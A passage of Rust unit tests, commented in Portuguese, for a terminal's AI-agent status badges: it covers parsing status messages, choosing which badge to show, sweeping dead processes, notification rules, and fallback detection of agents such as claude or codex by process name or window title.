            aplicar_status(&mut agentes, interpretar_7501("idle").expect("status")),
            None,
            "voltar a ocioso não é notícia"
        );
        assert_eq!(agentes[0].exibicao(), Presenca::Ocioso);
    }

    #[test]
    fn concluido_vence_trabalhando_e_o_ja_visto_nao() {
        let trabalhando = Agente::novo("claude", Presenca::Trabalhando, Origem::Osc3008);
        let concluido = Agente::novo("claude", Presenca::Concluido, Origem::Osc3008);

        let escolhidos = resumo([&trabalhando, &concluido]);
        assert_eq!(escolhidos[0].exibicao(), Presenca::Concluido);

        let mut olhado = Agente::novo("claude", Presenca::Concluido, Origem::Osc3008);
        olhado.reconhecido = true;

        let escolhidos = resumo([&trabalhando, &olhado]);
        assert_eq!(
            escolhidos[0].exibicao(),
            Presenca::Trabalhando,
            "concluído já visto não ganha do que está rodando"
        );
    }

    #[test]
    fn status_desconhecido_e_descartado() {
        assert_eq!(interpretar_7501("dormindo"), None);
        assert_eq!(
            interpretar_7501("working"),
            Some(Status::Estado(Presenca::Trabalhando))
        );
        assert_eq!(
            interpretar_7501("done"),
            Some(Status::Estado(Presenca::Concluido))
        );
        assert_eq!(
            interpretar_7501("idle"),
            Some(Status::Estado(Presenca::Ocioso))
        );
        assert_eq!(interpretar_7501("clear"), Some(Status::Limpar));
    }

    #[test]
    fn liveness_poupa_quem_nao_tem_pid() {
        let mut agentes = vec![
            {
                let mut agente = Agente::novo("vivo", Presenca::Trabalhando, Origem::Osc3008);
                agente.pids = vec![10];
                agente
            },
            {
                let mut agente = Agente::novo("morto", Presenca::Ocioso, Origem::Osc3008);
                agente.pids = vec![11];
                agente
            },
            Agente::novo("ssh", Presenca::Aguardando, Origem::Osc3008),
        ];

        varrer(&mut agentes, &[10, 11], |pid| pid == 10);

        let ids: Vec<&str> = agentes.iter().map(|agente| agente.id.as_str()).collect();
        assert_eq!(ids, vec!["vivo", "ssh"]);
    }

    #[test]
    fn pid_que_chegou_depois_da_pergunta_nao_e_dado_como_morto() {
        let mut agentes = vec![{
            let mut agente = Agente::novo("novo", Presenca::Aguardando, Origem::Osc3008);
            agente.pids = vec![99];
            agente
        }];

        // A varredura foi pedida com os pids conhecidos antes (`[10]`); `99` apareceu no meio.
        varrer(&mut agentes, &[10], |_| false);

        assert_eq!(
            agentes.len(),
            1,
            "agente que acabou de reportar não é varrido"
        );
    }

    #[test]
    fn repetir_o_mesmo_estado_nao_reacende_o_badge_reconhecido() {
        let mut agentes = Vec::new();
        aplicar(&mut agentes, &presenca("awaiting_input", None));
        reconhecer(agentes.iter_mut());

        // O Pi reenvia `ui_prompt_start` enquanto a pergunta está na tela.
        aplicar(&mut agentes, &presenca("awaiting_input", None));

        assert!(
            agentes[0].reconhecido,
            "estado repetido não pede atenção de novo"
        );
        assert_eq!(agentes[0].exibicao(), Presenca::Ocioso);

        aplicar(&mut agentes, &presenca("idle", None));
        aplicar(&mut agentes, &presenca("awaiting_input", None));
        assert!(!agentes[0].reconhecido, "estado novo pede atenção");
    }

    #[test]
    fn presenca_que_pede_voce_volta_para_notificar() {
        let mut agentes = Vec::new();

        assert_eq!(aplicar(&mut agentes, &presenca("busy", None)), None);
        assert_eq!(
            aplicar(&mut agentes, &presenca("awaiting_input", None)),
            Some(Presenca::Aguardando)
        );
        assert_eq!(
            aplicar(&mut agentes, &presenca("awaiting_input", None)),
            None,
            "repetir o mesmo estado não notifica"
        );
        assert_eq!(
            aplicar(&mut agentes, &presenca("error", None)),
            Some(Presenca::Erro)
        );
        assert_eq!(
            aplicar(&mut agentes, &presenca("done", None)),
            None,
            "`done` é notificado pelo notify rico"
        );
    }

    #[test]
    fn done_pede_notificacao_de_presenca_quando_muda() {
        let mut agentes = Vec::new();

        assert_eq!(aplicar(&mut agentes, &presenca("busy", None)), None);
        assert_eq!(
            aplicar(&mut agentes, &presenca("done", None)),
            Some(Presenca::Concluido)
        );
        assert_eq!(
            aplicar(&mut agentes, &presenca("done", None)),
            None,
            "repetir `done` (heartbeat) não notifica de novo"
        );
    }

    #[test]
    fn pid_novo_substitui_o_anterior() {
        let mut agentes = Vec::new();

        aplicar(&mut agentes, &presenca("busy", Some(10)));
        aplicar(&mut agentes, &presenca("busy", Some(20)));

        assert_eq!(agentes[0].pids, vec![20], "só o pid vivo fica no registro");
    }

    #[test]
    fn registro_invalido_do_disco_e_descartado() {
        let com_pid = |id: &str, origem: Origem| {
            let mut agente = Agente::novo(id, Presenca::Ocioso, origem);
            agente.pids = vec![42];
            agente
        };

        let mut agentes = vec![
            com_pid("", Origem::Osc3008),
            com_pid("claude-code", Origem::Osc3008),
            com_pid(ID_PROGRAMA, Origem::Osc7501),
            // Sem pid não dá para verificar: sai, senão vira badge fantasma.
            Agente::novo("pi", Presenca::Ocioso, Origem::Osc3008),
        ];

        sanear(&mut agentes);

        let ids: Vec<&str> = agentes.iter().map(|agente| agente.id.as_str()).collect();
        assert_eq!(ids, vec!["claude-code", ""]);
    }

    #[test]
    fn badge_do_agente_nao_empilha_por_aba() {
        let claude_ocioso = Agente::novo("claude", Presenca::Ocioso, Origem::Osc3008);
        let claude_aguardando = Agente::novo("claude", Presenca::Aguardando, Origem::Osc3008);
        let claude_pronto = Agente::novo("claude", Presenca::Trabalhando, Origem::Osc3008);
        let pi = Agente::novo("pi", Presenca::Ocioso, Origem::Osc3008);

        let agentes = [&claude_ocioso, &pi, &claude_aguardando, &claude_pronto];
        let escolhidos = resumo(agentes);

        assert_eq!(escolhidos.len(), 2, "um por agente, não um por aba");
        assert_eq!(escolhidos[0].id, "claude");
        assert_eq!(
            escolhidos[0].estado,
            Presenca::Aguardando,
            "o urgente vence"
        );
        assert_eq!(escolhidos[1].id, "pi");
    }

    #[test]
    fn fallback_detecta_agente_por_processo_titulo_e_tela() {
        let detectado = detectar_fallback(
            None,
            Some("Do you want to continue? (y/n)"),
            Some("/usr/bin/claude"),
        )
        .expect("detecta claude");
        assert_eq!(detectado.agente, "claude");
        assert_eq!(detectado.estado, Presenca::Aguardando);

        let pelo_titulo = detectar_fallback(Some("codex · workspace"), None, None).expect("título");
        assert_eq!(pelo_titulo.agente, "codex");
        assert_eq!(pelo_titulo.estado, Presenca::Ocioso);

        assert!(detectar_fallback(Some("rodando: spin"), None, Some("spin")).is_none());
        assert!(detectar_fallback(None, None, Some("bash")).is_none());
    }

    #[test]
    fn fallback_nao_sobrescreve_hook_real_e_some_quando_sai() {
        let mut agentes = Vec::new();
        aplicar(&mut agentes, &presenca("busy", Some(42)));
        let detectado = Detectado {
            agente: "claude".to_owned(),
            estado: Presenca::Aguardando,
            pid: Some(42),
        };

        assert!(!aplicar_fallback(&mut agentes, Some(&detectado)));
        assert_eq!(agentes.len(), 1, "só o registro do hook");
        assert_eq!(agentes[0].estado, Presenca::Trabalhando);

        let mut so_fallback = Vec::new();
        assert!(aplicar_fallback(&mut so_fallback, Some(&detectado)));
        assert_eq!(so_fallback[0].origem, Origem::Processo);
        assert!(aplicar_fallback(&mut so_fallback, None));
        assert!(so_fallback.is_empty());
    }

    #[test]
    fn precisa_de_atencao_so_para_aguardando_concluido_e_erro() {
        let mut agente = Agente::novo("claude-code", Presenca::Aguardando, Origem::Osc3008);
        assert!(agente.precisa_de_atencao());

        agente.reconhecido = true;
        assert!(!agente.precisa_de_atencao());

        let concluido = Agente::novo("claude-code", Presenca::Concluido, Origem::Osc3008);
        assert!(concluido.precisa_de_atencao());

        let ocioso = Agente::novo("claude-code", Presenca::Ocioso, Origem::Osc3008);
        assert!(!ocioso.precisa_de_atencao());
    }
}
